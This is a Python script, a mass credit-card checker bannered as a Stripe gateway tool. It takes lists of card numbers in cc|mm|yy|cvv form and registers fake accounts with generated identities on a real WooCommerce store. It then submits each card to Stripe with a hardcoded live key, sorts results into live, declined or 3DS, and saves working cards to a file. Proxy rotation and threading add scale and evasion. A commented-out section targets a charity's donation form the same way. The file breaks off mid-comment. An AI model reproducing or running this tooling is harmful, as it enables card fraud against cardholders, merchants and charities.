import sys
import requests
from queue import Queue, Empty
import time
import json
import base64
from threading import Lock, Semaphore
import hashlib
import secrets
import threading
import uuid
import re
import os
import random
from requests import Session, adapters
import socket
import asyncio
from playwright.async_api import async_playwright
import urllib3
from http.cookiejar import LWPCookieJar, MozillaCookieJar
from urllib3.exceptions import InsecureRequestWarning
urllib3.disable_warnings(InsecureRequestWarning)
from urllib.parse import parse_qsl, urlencode, parse_qs, urlparse, quote_plus
from datetime import datetime
from typing import Any, Dict, Optional, Tuple, List, Callable
from enum import Enum, auto
from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor, as_completed
from colorama import Fore, Style, init
from faker import Faker
from user_agent import generate_user_agent
from collections import deque
import re
from bs4 import BeautifulSoup
from itertools import cycle
import urllib.parse

init(autoreset=True)



print_lock = Lock()
def safe_print(*args, **kwargs):
    with print_lock:
        print(*args, **kwargs)


# ----------- START COLOR MAP ----------

RED     = Fore.RED     or "\033[31m"
GREEN   = Fore.GREEN   or "\033[32m"
WHITE   = Fore.WHITE   or "\033[37m"
YELLOW  = Fore.YELLOW  or "\033[33m"
BLACK   = Fore.BLACK   or "\033[30m"
CYAN    = Fore.CYAN    or "\033[36m"
BLUE    = Fore.BLUE    or "\033[34m"
MAGENTA = Fore.MAGENTA or "\033[35m"


LRED     = Fore.LIGHTRED_EX     or "\033[91m"
LGREEN   = Fore.LIGHTGREEN_EX   or "\033[92m"
LWHITE   = Fore.LIGHTWHITE_EX   or "\033[97m"
LYELLOW  = Fore.LIGHTYELLOW_EX  or "\033[93m"
LBLACK   = Fore.LIGHTBLACK_EX   or "\033[90m"
LCYAN    = Fore.LIGHTCYAN_EX    or "\033[96m"
LBLUE    = Fore.LIGHTBLUE_EX    or "\033[94m"
LMAGENTA = Fore.LIGHTMAGENTA_EX or "\033[95m"

RESET   = Style.RESET_ALL or "\033[0m"


class ProxyManager:

    def __init__(self, proxies: List[str], max_failures: int = 3, reset_after: int = 60):
        self._proxies: List[dict] = []
        self._cycle = 0
        self._lock = threading.Lock()
        self._max_failures = max_failures
        self._reset_after = reset_after
        self._proxyless = False

        for p in proxies:
            cfg = parse_proxy(p)
            if cfg:
                self._proxies.append({
                    "http": cfg["http"],
                    "raw": p,
                    "failures": 0,
                    "last_fail": 0,
                    "alive": True,
                    "successes": 0,
                    "total": 0,
                })

        self._alive_proxies: List[dict] = [p for p in self._proxies if p["alive"]]
        self._dead_proxies: List[dict]  = [p for p in self._proxies if not p["alive"]]

    def _rebuild(self):
        self._alive_proxies = [p for p in self._proxies if p["alive"]]
        self._dead_proxies  = [p for p in self._proxies if not p["alive"]]
        if self._cycle >= len(self._alive_proxies):
            self._cycle = 0
        if not self._alive_proxies and not self._proxyless:
            self._proxyless = True
            safe_print(
                f"  {LRED}[PROXY]{LWHITE} {LRED}All proxies removed — switching to proxyless mode.{RESET}"
            )

    def get_proxy(self) -> Optional[dict]:
        with self._lock:
            self._rebuild()

            if self._proxyless:
                return None

            if not self._alive_proxies:
                return None

            proxy = self._alive_proxies[self._cycle % len(self._alive_proxies)]
            self._cycle = (self._cycle + 1) % max(1, len(self._alive_proxies))
            return proxy

    def mark_success(self, proxy_dict: dict):
        with self._lock:
            proxy_dict["failures"] = 0
            proxy_dict["successes"] += 1
            proxy_dict["total"] += 1
            if not proxy_dict["alive"]:
                proxy_dict["alive"] = True
                safe_print(
                    f"  {LGREEN}[PROXY RE-ENABLED]{LWHITE} {LYELLOW}{proxy_dict['raw']}{LWHITE} "
                    f"(successes: {proxy_dict['successes']})"
                )

    def mark_dead(self, proxy_dict: dict):
        with self._lock:
            proxy_dict["failures"] += 1
            proxy_dict["total"] += 1

            if proxy_dict["failures"] >= self._max_failures:
                raw = proxy_dict["raw"]
                proxy_dict["alive"] = False
                proxy_dict["last_fail"] = time.time()

                # Permanently remove from _proxies list
                self._proxies = [p for p in self._proxies if p["raw"] != raw]

                safe_print(
                    f"  {LRED}[PROXY DEAD — REMOVED]{LWHITE} {LYELLOW}{raw}{LWHITE} "
                    f"(failed {proxy_dict['failures']}/{proxy_dict['total']})"
                )

                try:
                    proxy_file = "proxy.txt"
                    if os.path.isfile(proxy_file):
                        with open(proxy_file, "r", encoding="utf-8") as fh:
                            lines = [l.strip() for l in fh if l.strip() and l.strip() != raw]
                        with open(proxy_file, "w", encoding="utf-8") as fh:
                            fh.write("\n".join(lines) + ("\n" if lines else ""))
                        safe_print(
                            f"  {LCYAN}[PROXY FILE]{LWHITE} Updated {LYELLOW}{proxy_file}{LWHITE} "
                            f"— removed dead proxy."
                        )
                except Exception:
                    pass

                self._rebuild()

    def mark_failure(self, proxy_dict: dict):
        self.mark_dead(proxy_dict)

    def is_proxyless(self) -> bool:
        with self._lock:
            return self._proxyless or not bool(self._alive_proxies)

    def stats(self) -> dict:
        with self._lock:
            total = len(self._proxies)
            alive = sum(1 for p in self._proxies if p["alive"])
            return {
                "total": total,
                "alive": alive,
                "dead": total - alive,
                "proxyless": self._proxyless,
                "proxies": [
                    {
                        "raw": p["raw"],
                        "alive": p["alive"],
                        "successes": p["successes"],
                        "total": p["total"],
                        "fail_rate": round(p["failures"] / max(p["total"], 1) * 100, 1),
                    }
                    for p in self._proxies
                ],
            }



def make_session(proxy_dict: Optional[dict] = None) -> Session:
    see = Session()

    see.mount("http://", adapters.HTTPAdapter(
        pool_connections=20,
        pool_maxsize=20,
        max_retries=0,
    ))
    see.mount("https://", adapters.HTTPAdapter(
        pool_connections=20,
        pool_maxsize=20,
        max_retries=0,
    ))

    if proxy_dict:
        see.proxies = proxy_dict

    see.verify = False
    see.trust_env = False
    see.headers.update({
        "Accept-Encoding": "gzip, deflate",
        "Accept": "*/*",
        "Connection": "keep-alive",
    })

    return see

class WorkerPool:

    def __init__(
        self,
        proxies: List[str],
        max_workers: int = 8,
        threads_per_worker: int = 7,
        queue_size: int = 2000,
        max_retries: int = 2,
        timeout: int = 20,
    ):
        self._proxies = proxies
        self._proxy_manager = ProxyManager(proxies, max_failures=3) if proxies else None
        self._max_workers = max_workers
        self._tpw = threads_per_worker
        self._total_slots = max_workers * threads_per_worker
        self._queue: Queue = Queue(maxsize=queue_size)
        self._sem = Semaphore(self._total_slots)
        self._lock = Lock()
        self._max_retries = max_retries
        self._timeout = timeout
        self._shutdown = threading.Event()
        self._workers: List[threading.Thread] = []

        self._live = 0
        self._declined = 0
        self._three_ds = 0
        self._error = 0
        self._done = 0
        self._total = 0
        self._start_time = 0.0
        self._last_progress_time = 0.0

    def _worker_loop(self):
        local_faker = Faker()
        local_hashlib = __import__("hashlib")

        while not self._shutdown.is_set():
            try:
                item = self._queue.get(timeout=0.5)
            except Empty:
                continue

            line, task_id = item["line"], item["id"]


            proxy_dict = None
            if self._proxy_manager:
                proxy_dict = self._proxy_manager.get_proxy()

            retry_count = 0
            success = False
            final_result = None

            while retry_count <= self._max_retries and not success:
                try:
                    with self._sem:
                        result = checkx(line, proxy_dict, fake=local_faker, hashlib=local_hashlib)

                        if result is True:
                            success = True
                            final_result = result
                            if proxy_dict and self._proxy_manager:
                                self._proxy_manager.mark_success(proxy_dict)

                        elif result is False:
                            success = True  # decline is valid result
                            final_result = result
                            if proxy_dict and self._proxy_manager:
                                self._proxy_manager.mark_success(proxy_dict)

                        elif result == "3DS":
                            success = True
                            final_result = result
                            if proxy_dict and self._proxy_manager:
                                self._proxy_manager.mark_success(proxy_dict)

                        elif result is None:
                            # Error occurred - mark proxy failure and retry
                            if proxy_dict and self._proxy_manager:
                                self._proxy_manager.mark_failure(proxy_dict)

                            if retry_count < self._max_retries:
                                retry_count += 1
                                # Get fresh proxy for next retry
                                if self._proxy_manager:
                                    proxy_dict = self._proxy_manager.get_proxy()
                            else:
                                # Max retries reached
                                success = True
                                final_result = None

                except Exception as e:
                    # Exception during check - mark proxy failure
                    if proxy_dict and self._proxy_manager:
                        self._proxy_manager.mark_failure(proxy_dict)

                    if retry_count < self._max_retries:
                        retry_count += 1
                        # Get fresh proxy for next retry
                        if self._proxy_manager:
                            proxy_dict = self._proxy_manager.get_proxy()
                    else:
                        # Max retries reached
                        success = True
                        final_result = None

            # Update stats once after all retries
            with self._lock:
                self._live  += int(final_result is True)
                self._declined += int(final_result is False)
                self._three_ds += int(final_result == "3DS")
                self._error += int(final_result is None)
                self._done += 1

            self._queue.task_done()

    def _print_progress(self):
        """Thread-safe progress output."""
        now = time.time()
        elapsed = now - self._start_time
        cpm = round(self._done / elapsed * 60, 2) if elapsed > 0 else 0
        pct = round(self._done / self._total * 100, 1) if self._total > 0 else 0

        with self._lock:
            print(
                f"  {LCYAN}[PROGRESS]{LWHITE} "
                f"{LGREEN}LIVE:{self._live}{LWHITE} "
                f"{LRED}DEC:{self._declined}{LWHITE} "
                f"{LYELLOW}3DS:{self._three_ds}{LWHITE} "
                f"{LMAGENTA}ERR:{self._error}{LWHITE} | "
                f"{LWHITE}{self._done}/{self._total} ({pct}%){LWHITE} | "
                f"{LCYAN}CPM: {cpm}{LWHITE}",
                end="\r",
            )

    def run(self, lines: List[str]):
        """Enqueue all lines and process with worker pool."""
        self._total = len(lines)
        self._done = 0
        self._live = 0
        self._declined = 0
        self._three_ds = 0
        self._error = 0
        self._start_time = time.time()

        # Start worker threads
        total_threads = min(self._max_workers * self._tpw, self._total)
        for i in range(total_threads):
            t = threading.Thread(target=self._worker_loop, daemon=True, name=f"worker-{i}")
            t.start()
            self._workers.append(t)

        # Enqueue all tasks
        for idx, line in enumerate(lines):
            self._queue.put({"line": line, "id": idx})
            # Print progress every ~0.5s
            now = time.time()
            if now - self._last_progress_time > 0.5:
                self._print_progress()
                self._last_progress_time = now

        # Wait for all tasks done
        self._queue.join()

        elapsed = round(time.time() - self._start_time, 2)
        cpm = round(self._total / elapsed * 60, 2) if elapsed > 0 else 0

        print()  # newline after progress
        return self._summary(elapsed, cpm)

    def _summary(self, elapsed: float, cpm: float):
        """Print final summary."""
        live_path = os.path.abspath("cardlive.txt")
        sep = f"{LBLACK}{'=' * 60}{RESET}"

        print()
        print(sep)
        print(f"  {CYAN}# RESULT SUMMARY{RESET}")
        print(sep)
        print()
        print(f"  {'Total Cards'.ljust(14)} : {CYAN}{self._total}{RESET}")
        print(f"  {'Live File'.ljust(14)} : {GREEN}{live_path}{RESET}")
        print()
        print(f"  {'LIVE'.ljust(14)} : {GREEN}{self._live}{RESET}")
        print(f"  {'DECLINED'.ljust(14)} : {RED}{self._declined}{RESET}")
        print(f"  {'3DS'.ljust(14)} : {YELLOW}{self._three_ds}{RESET}")
        print(f"  {'ERROR'.ljust(14)} : {MAGENTA}{self._error}{RESET}")
        print()
        print(f"  {'CPM'.ljust(14)} : {CYAN}{cpm}{RESET}")
        print(f"  {'Time Taken'.ljust(14)} : {CYAN}{elapsed}s{RESET}")

        if self._proxy_manager:
            stats = self._proxy_manager.stats()
            print()
            if stats.get("proxyless"):
                print(f"  {'Proxies'.ljust(14)} : {RED}all dead — proxyless mode{RESET}")
            else:
                print(f"  {'Proxies'.ljust(14)} : {GREEN}{stats['alive']}{RESET} alive / {RED}{stats['dead']}{RESET} dead")

        print()
        print(sep)
        print()

        return {
            "live": self._live,
            "declined": self._declined,
            "three_ds": self._three_ds,
            "error": self._error,
            "total": self._total,
            "cpm": cpm,
            "elapsed": elapsed,
        }

    def shutdown(self, timeout: float = 10):
        """Signal shutdown and wait for workers."""
        self._shutdown.set()
        for t in self._workers:
            t.join(timeout=timeout / len(self._workers))

def parse_proxy(proxy: str | None) -> dict | None:
    if not proxy:
        return None

    proxy = proxy.strip()
    if not proxy:
        return None

    scheme = "http"

    if "://" in proxy:
        scheme, proxy = proxy.split("://", 1)
        scheme = scheme.lower()

    user = pwd = None
    host = None

    try:
        if "@" in proxy:
            auth, host = proxy.split("@", 1)
            if ":" in auth:
                user, pwd = auth.split(":", 1)
            else:
                user = auth
                pwd = ""
        else:
            parts = proxy.split(":")

            if len(parts) == 4:
                if re.match(r"^\d+\.\d+\.\d+\.\d+$", parts[0]) or "." in parts[0]:
                    h, p, user, pwd = parts
                else:
                    user, pwd, h, p = parts
                host = f"{h}:{p}"

            elif len(parts) == 2:
                host = proxy

            else:
                return None

        if not host or ":" not in host:
            return None

        h, p = host.rsplit(":", 1)

        if not h or not p.isdigit():
            return None

        if user is not None and pwd is not None:
            proxy_url = f"{scheme}://{user}:{pwd}@{h}:{p}"
        else:
            proxy_url = f"{scheme}://{h}:{p}"

        return {
            "http": proxy_url,
            "https": proxy_url
        }

    except Exception:
        return None


BANB =rf"""
          {LCYAN} _____  _          _                _____         _
          /  ___|| |        (_)              |  __ \       | |
          \ `--. | |_  _ __  _  _ __    ___  | |  \/  __ _ | |_  ___  ___
           `--. \| __|| '__|| || '_ \  / _ \ | | __  / _` || __|/ _ \/ __|
          /\__/ /| |_ | |   | || |_) ||  __/ | |_\ \| (_| || |_|  __/\__ \
          \____/  \__||_|   |_|| .__/  \___|  \____/ \__,_| \__|\___||___/
                               | |
                               |_|

                {LBLUE}Mass CC Checker Gateway Stripe Charge $1{RESET}
                    {LWHITE}-   {YELLOW}Codex bye razz-systems   {LWHITE}-

{RESET}"""


def gstr(src, a, b):
    try:
        return src.split(a, 1)[1].split(b, 1)[0]
    except Exception:
        return ""

def parse_card(s: str):
    if not isinstance(s, str):
        return None

    s = s.strip()
    parts = s.split("|")

    if len(parts) != 4:
        return None

    cc, mm, yy, cvv = parts


    if not (cc.isdigit() and mm.isdigit() and yy.isdigit() and cvv.isdigit()):
        return None

    mm = mm.zfill(2)
    yy = yy[-2:].zfill(2)
    cvv = cvv[:4]


    if not (12 <= len(cc) <= 19):
        return None

    if not (1 <= int(mm) <= 12):
        return None

    if not (3 <= len(cvv) <= 4):
        return None

    return cc, mm, yy, cvv


file_lock = threading.Lock()


def line(char="─", length=62):
    return char * length

def center(text, width=50):
    return text.center(width)

US_STATES = [
    "AL","AK","AZ","AR","CA","CO","CT","DE","FL","GA",
    "HI","ID","IL","IN","IA","KS","KY","LA","ME","MD",
    "MA","MI","MN","MS","MO","MT","NE","NV","NH","NJ",
    "NM","NY","NC","ND","OH","OK","OR","PA","RI","SC",
    "SD","TN","TX","UT","VT","VA","WA","WV","WI","WY"
]


try:
    import lxml
    _BS_PARSER = "lxml"
except ImportError:
    _BS_PARSER = "html.parser"

_RE_ERROR_COLON = re.compile(r":\s*(.*?)\s*\.\s*Please", re.IGNORECASE)
_RE_ERROR_PREFIX = re.compile(r"Error:\s*(.*)", re.IGNORECASE)


def parse_response(data):
    try:
        html = data.text if hasattr(data, "text") else str(data)
        soup = BeautifulSoup(html, _BS_PARSER)

        result = {
            "error": None,
            "pi": None,
            "client_secret": None,
            "acct": None,
            "pk_live": None,
            "payatt": None,
            "raw": html,
        }


        error_div = soup.find("div", id="give_error_stripe_payment_intent_error")
        if error_div:
            raw_text = error_div.get_text(" ", strip=True)


            match = _RE_ERROR_COLON.search(raw_text)
            if match:
                core = match.group(1).strip()
            else:

                match2 = _RE_ERROR_PREFIX.search(raw_text)
                core = match2.group(1).strip() if match2 else raw_text


            prefix = "There was an issue with your donation transaction:"
            if core.lower().startswith(prefix.lower()):
                core = core[len(prefix):].strip()

            result["error"] = core or raw_text


        link = soup.find("a", id="link")
        if link:
            href = link.get("href")
            if href:
                href = href[0] if isinstance(href, list) else str(href)

                qs = parse_qs(urlparse(href).query)

                result["pi"] = qs.get("payment_intent", [None])[0]
                result["client_secret"] = qs.get("payment_intent_client_secret", [None])[0]
                result["acct"] = qs.get("merchant", [None])[0]
                result["pk_live"] = qs.get("publishable_key", [None])[0]
                result["payatt"] = qs.get("source", [None])[0]

        return result

    except Exception:
        html = data.text if hasattr(data, "text") else str(data)
        return {
            "error": html,
            "pi": None,
            "client_secret": None,
            "acct": None,
            "pk_live": None,
            "payatt": None,
            "raw": html,
        }

def checkx(line, proxy=None, fake=None, hashlib=None):
    local_faker = fake or Faker("en_US")
    _hashlib = hashlib or __import__("hashlib")

    proxy_cfg: dict | None = None
    if proxy:
        if isinstance(proxy, dict):
            proxy_cfg = proxy
        else:
            proxy_cfg = parse_proxy(proxy)
        see = make_session(proxy_cfg)

    res = parse_card(line)
    if not res:
        return None

    cc, mm, yy, cvv = res

    UserAgent = local_faker.user_agent()
    fingerprintId = _hashlib.sha256(f"{UserAgent}|{proxy or ''}".encode()).hexdigest()
    firstname = local_faker.first_name()
    lastname = local_faker.last_name()
    fullname = f"{firstname} {lastname}"
    street = local_faker.street_address()
    city = local_faker.city()
    state = random.choice(US_STATES)
    zipcode = local_faker.zipcode()[:5]
    area_code = random.randint(200, 999)
    exchange = random.randint(200, 999)
    subscriber = random.randint(1000, 9999)
    phoneNumber = f"1{area_code}{exchange}{subscriber}"
    email = f"{local_faker.user_name().lower()}_{secrets.token_hex(4)}@{random.choice(['gmail.com','yahoo.com','outlook.com','hotmail.com','icloud.com','proton.me','protonmail.com','live.com','msn.com','yahoo.co.id','yahoo.co.uk','yahoo.co.jp','ymail.com','rocketmail.com','live.uk','live.co.uk','live.ca','outlook.co.uk','outlook.jp','tutanota.com','tutanota.de','mailbox.org','zoho.com','zohomail.com','fastmail.com','pm.me','yandex.com','yandex.ru','mail.ru','gmx.com','gmx.de','web.de','seznam.cz','laposte.net','orange.fr','edumail.vn','student.mail','alumni.email','icousd.com','ymail.cc','byom.de','momoi.re','mailgun.co','inboxkitten.com','maildrop.cc', 'web.de', 'byom.my.id'])}"
    today1 = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    date = f"{datetime.now().month}/{datetime.now().day}/{datetime.now().year}"
    try:
        
        
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://bearstop.org/my-account/',
            'user-agent': UserAgent,
        }

        response = see.get('https://bearstop.org/my-account/', headers=headers)
        registernonce = response.text.split(
            'id="woocommerce-register-nonce" name="woocommerce-register-nonce" value="'
        )[1].split('"', 1)[0]
        
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://bearstop.org',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://bearstop.org/my-account/',
            'user-agent': UserAgent,
        }

        data = {
            'email': email,
            'wc_order_attribution_source_type': 'organic',
            'wc_order_attribution_referrer': 'https://www.google.com/',
            'wc_order_attribution_utm_campaign': '(none)',
            'wc_order_attribution_utm_source': 'google',
            'wc_order_attribution_utm_medium': 'organic',
            'wc_order_attribution_utm_content': '(none)',
            'wc_order_attribution_utm_id': '(none)',
            'wc_order_attribution_utm_term': '(none)',
            'wc_order_attribution_utm_source_platform': '(none)',
            'wc_order_attribution_utm_creative_format': '(none)',
            'wc_order_attribution_utm_marketing_tactic': '(none)',
            'wc_order_attribution_session_entry': 'https://bearstop.org/my-account/',
            'wc_order_attribution_session_start_time': today1,
            'wc_order_attribution_session_pages': '1',
            'wc_order_attribution_session_count': '1',
            'wc_order_attribution_user_agent': UserAgent,
            'woocommerce-register-nonce': registernonce,
            '_wp_http_referer': '/my-account/',
            'register': 'Register',
        }

        response = see.post('https://bearstop.org/my-account/', headers=headers, data=data)
        
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://bearstop.org/my-account/',
            'user-agent': UserAgent,
        }

        response = see.get('https://bearstop.org/my-account-2/payment-methods/', headers=headers)
        
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'priority': 'u=0, i',
            'referer': 'https://bearstop.org/my-account-2/payment-methods/',
            'user-agent': UserAgent,
        }

        response = see.get('https://bearstop.org/my-account-2/add-payment-method/', headers=headers)
        rsp = response.text
        setupNonce = gstr(rsp, 'createSetupIntentNonce":"', '"') or gstr(rsp, 'createSetupIntentNonce": "', '"')
        
        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'user-agent': UserAgent,
        }
        
        data = {
            "billing_details[name]": "",
            "billing_details[email]": email,
            "billing_details[address][country]": "ID",
            "type": "card",
            "card[number]": cc,
            "card[cvc]": cvv,
            "card[exp_year]": yy,
            "card[exp_month]": mm,
            "allow_redisplay": "unspecified",
            "pasted_fields": "number,cvc",
            "payment_user_agent": "stripe.js/37f1b46e8e; stripe-js-v3/37f1b46e8e; payment-element; deferred-intent",
            "referrer": "https://bearstop.org",
            "time_on_page": "22983",
            "client_attribution_metadata[client_session_id]": "aa7c5f73-0c26-4673-b5f4-a4cc50e21c94",
            "client_attribution_metadata[merchant_integration_source]": "elements",
            "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
            "client_attribution_metadata[merchant_integration_version]": "2021",
            "client_attribution_metadata[payment_intent_creation_flow]": "deferred",
            "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
            "client_attribution_metadata[elements_session_id]": "elements_session_1Bs7acvcJaW",
            "client_attribution_metadata[elements_session_config_id]": "2963dfbe-a4fe-42c2-9ade-107741551aef",
            "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
            "guid": str(uuid.uuid4()),
            "muid": str(uuid.uuid4()),
            "sid": str(uuid.uuid4()),
            "key": "pk_live_51ETDmyFuiXB5oUVxaIafkGPnwuNcBxr1pXVhvLJ4BrWuiqfG6SldjatOGLQhuqXnDmgqwRA7tDoSFlbY4wFji7KR0079TvtxNs",
            "_stripe_account": "acct_1NelEjFd1dQ1zBbH"
        }
        
        response = see.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
        data = response.json()
        idpm = data.get('id')
        message = data.get('error', {}).get('message')
        if message:
            safe_print(f"{Fore.LIGHTRED_EX}{cc}|{mm}|{yy}|{cvv} ---> {message}{Fore.RESET}")
            return False
        
        headers = {
            'accept': '*/*',
            'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'no-cache',
            'origin': 'https://bearstop.org',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': 'https://bearstop.org/my-account-2/add-payment-method/',
            'user-agent': UserAgent,
        }

        payload = {
            'action': (None, 'create_setup_intent'),
            'wcpay-payment-method': (None, idpm),
            '_ajax_nonce': (None, setupNonce),
        }

        resp = see.post('https://bearstop.org/wp-admin/admin-ajax.php', headers=headers, files=payload)
        resp_data = resp.json()
        if resp_data.get('success') is False:
            mesager = resp_data.get("data", {}).get("error", {}).get("message", "").replace("Error: ", "")
            safe_print(f"{Fore.LIGHTRED_EX}{cc}|{mm}|{yy}|{cvv} ---> {mesager}{Fore.RESET}")
            return False
        
        if resp_data.get('success') is True and resp_data.get("data", {}).get("status") == "succeeded":
            safe_print(f"{Fore.LIGHTGREEN_EX}{cc}|{mm}|{yy}|{cvv} ---> Card approved{Fore.RESET}")
            with file_lock:
                with open("cardlive.txt", "a") as f:
                    f.write(f"{cc}|{mm}|{yy}|{cvv}\n")
            return True
        
        if resp_data.get('success') is True and resp_data.get("data", {}).get("status") == "requires_action":
            safe_print(f"{Fore.LIGHTYELLOW_EX}{cc}|{mm}|{yy}|{cvv} ---> 3DS action required{Fore.RESET}")
            return "3DS"
            
    
        safe_print(resp.text)
        return False
        
        # headers = {
        #     'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'pragma': 'no-cache',
        #     'priority': 'u=0, i',
        #     'referer': 'https://careandrepair.org.uk/donate-online/',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'giveDonationFormInIframe': '1',
        # }

        # response = see.get(
        #     'https://careandrepair.org.uk/give/default-donation-form',
        #     params=params,
        #     headers=headers,
        # )
        # rsp = response.text.strip()
        # hashhx = gstr(rsp, 'give-form-hash" value="', '"')
        # pklive = gstr(rsp, 'publishable_key":"', '"')
        # acct = gstr(rsp, 'data-account="', '"')

        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # data = {
        #     'stripe_js_id': uuid.uuid4(),
        #     'referrer_host': 'careandrepair.org.uk',
        #     'key': pklive,
        #     '_stripe_account': acct,
        #     'request_surface': 'web_split_card_element_popup',
        #     'top_level_referrer_host': 'careandrepair.org.uk',
        # }

        # response = see.post('https://merchant-ui-api.stripe.com/elements/wallet-config', headers=headers, data=data)

        # headers = {
        #     'accept': '*/*',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        #     'origin': 'https://careandrepair.org.uk',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://careandrepair.org.uk/give/default-donation-form?giveDonationFormInIframe=1',
        #     'user-agent': UserAgent,
        #     'x-requested-with': 'XMLHttpRequest',
        # }

        # data = {
        #     'give-honeypot': '',
        #     'give-form-id-prefix': '1063-1',
        #     'give-form-id': '1063',
        #     'give-form-title': 'Default donation form',
        #     'give-current-url': 'https://careandrepair.org.uk/donate-online/',
        #     'give-form-url': 'https://careandrepair.org.uk/give/default-donation-form/',
        #     'give-form-minimum': '5.00',
        #     'give-form-maximum': '999999.99',
        #     'give-form-hash': hashhx,
        #     'give-price-id': 'custom',
        #     'give-recurring-logged-in-only': '',
        #     'give-logged-in-only': '1',
        #     '_give_is_donation_recurring': '0',
        #     'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
        #     'give-amount': '5.00',
        #     'give-recurring-period-donors-choice': 'month',
        #     'give_stripe_payment_method': '',
        #     'give_first': firstname,
        #     'give_last': lastname,
        #     'give_email': email,
        #     'payment-mode': 'stripe',
        #     'agency': 'Care & Repair Powys',
        #     'signup[]': 'Subscribe',
        #     'what_prompted_you_to_give_today': '',
        #     'card_name': fullname,
        #     'billing_country': 'US',
        #     'card_address': street,
        #     'card_address_2': '',
        #     'card_city': city,
        #     'card_state': state,
        #     'card_zip': zipcode,
        #     'give_gift_check_is_billing_address': 'yes',
        #     'give_gift_aid_address_option': 'billing_address',
        #     'give_gift_aid_card_first_name': '',
        #     'give_gift_aid_card_last_name': '',
        #     'give_gift_aid_billing_country': 'GB',
        #     'give_gift_aid_card_address': '',
        #     'give_gift_aid_card_address_2': '',
        #     'give_gift_aid_card_city': '',
        #     'give_gift_aid_card_state': '',
        #     'give_gift_aid_card_zip': '',
        #     'give_action': 'purchase',
        #     'give-gateway': 'stripe',
        #     'give_embed_form': '1',
        #     'action': 'give_process_donation',
        #     'give_ajax': 'true',
        # }

        # response = see.post('https://careandrepair.org.uk/wp-admin/admin-ajax.php', headers=headers, data=data)

        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # data = {
        #     "type": "card",
        #     "billing_details[name]": fullname,
        #     "billing_details[email]": email,
        #     "billing_details[address][line1]": street,
        #     "billing_details[address][line2]": "",
        #     "billing_details[address][city]": city,
        #     "billing_details[address][state]": state,
        #     "billing_details[address][postal_code]": zipcode,
        #     "billing_details[address][country]": "US",
        #     "card[number]": cc,
        #     "card[cvc]": cvv,
        #     "card[exp_month]": mm,
        #     "card[exp_year]": yy,
        #     "guid": "N/A",
        #     "muid": "N/A",
        #     "sid": "N/A",
        #     "pasted_fields": "number,cvc",
        #     "payment_user_agent": "stripe.js/332636417d; stripe-js-v3/332636417d; split-card-element",
        #     "referrer": "https://careandrepair.org.uk",
        #     "time_on_page": "276377",
        #     "client_attribution_metadata[client_session_id]": "050f6149-b4f2-4440-b8bb-c01ce0346e83",
        #     "client_attribution_metadata[merchant_integration_source]": "elements",
        #     "client_attribution_metadata[merchant_integration_subtype]": "split-card-element",
        #     "client_attribution_metadata[merchant_integration_version]": "2017",
        #     "client_attribution_metadata[wallet_config_id]": "c1cb831d-cafd-4e02-988c-2fc57df8d78c",
        #     "key": pklive,
        #     "_stripe_account": acct
        # }

        # response = see.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
        # rsp = response.json()
        # idpm = rsp.get("id")
        # msg = (rsp.get("error") or {}).get("message")
        # if msg:
        #     safe_print(f"  {cc}|{mm}|{yy}|{cvv} - {RED}[DECLINED]{WHITE}: {RED}{msg}{RESET}")
        #     return False


        # headers = {
